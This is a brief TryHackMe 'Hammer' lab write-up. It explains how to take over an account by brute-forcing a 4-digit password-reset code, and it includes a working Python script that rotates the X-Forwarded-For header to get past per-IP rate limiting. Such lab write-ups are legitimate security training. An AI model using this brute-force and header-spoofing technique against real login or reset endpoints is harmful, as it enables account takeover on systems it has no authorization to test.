# OTP Brute-Force with Rate-Limit Bypass — "Hammer"

**Platform:** TryHackMe (Hammer) · **Vuln:** weak 4-digit OTP + bypassable rate limiting

## Attack chain
1. Enumerate web app for exposed files (found `config.php`, empty).
2. Trigger password reset for known email `test@hammer.thm`.
3. Brute-force the 4-digit OTP on the reset endpoint.
4. Beat the rate limiter by rotating the `X-Forwarded-For` header each request.

## Script shape (`hammer.py`)
```python
import requests

url = "http://TARGET-IP:1337/reset_password.php"
session_id = "PHPSESSID-VALUE"   # fresh per reset
s_param     = "175"              # the s= value from the reset flow

for otp in range(0, 10000):
    code = f"{otp:04d}"
    headers = {"X-Forwarded-For": f"127.0.0.{otp % 255}"}  # rotate each req
    cookies = {"PHPSESSID": session_id}
    data = {"recovery_code": code, "s": s_param}
    r = requests.post(url, headers=headers, cookies=cookies, data=data,
                      allow_redirects=False)
    if "incorrect" not in r.text.lower():
        print(f"[+] OTP found: {code}")
        break
```

## Gotchas
- The OTP **expires on a timer** — if the loop is too slow it dies mid-run;
  restart the forgot-password flow to get fresh `PHPSESSID` + `s=`.
- Verify imports and variable definitions at the top before running.
- Rotating `X-Forwarded-For` is what defeats per-IP throttling.

---

<div align="center">

**Author | Gresa Hisa**

</div>
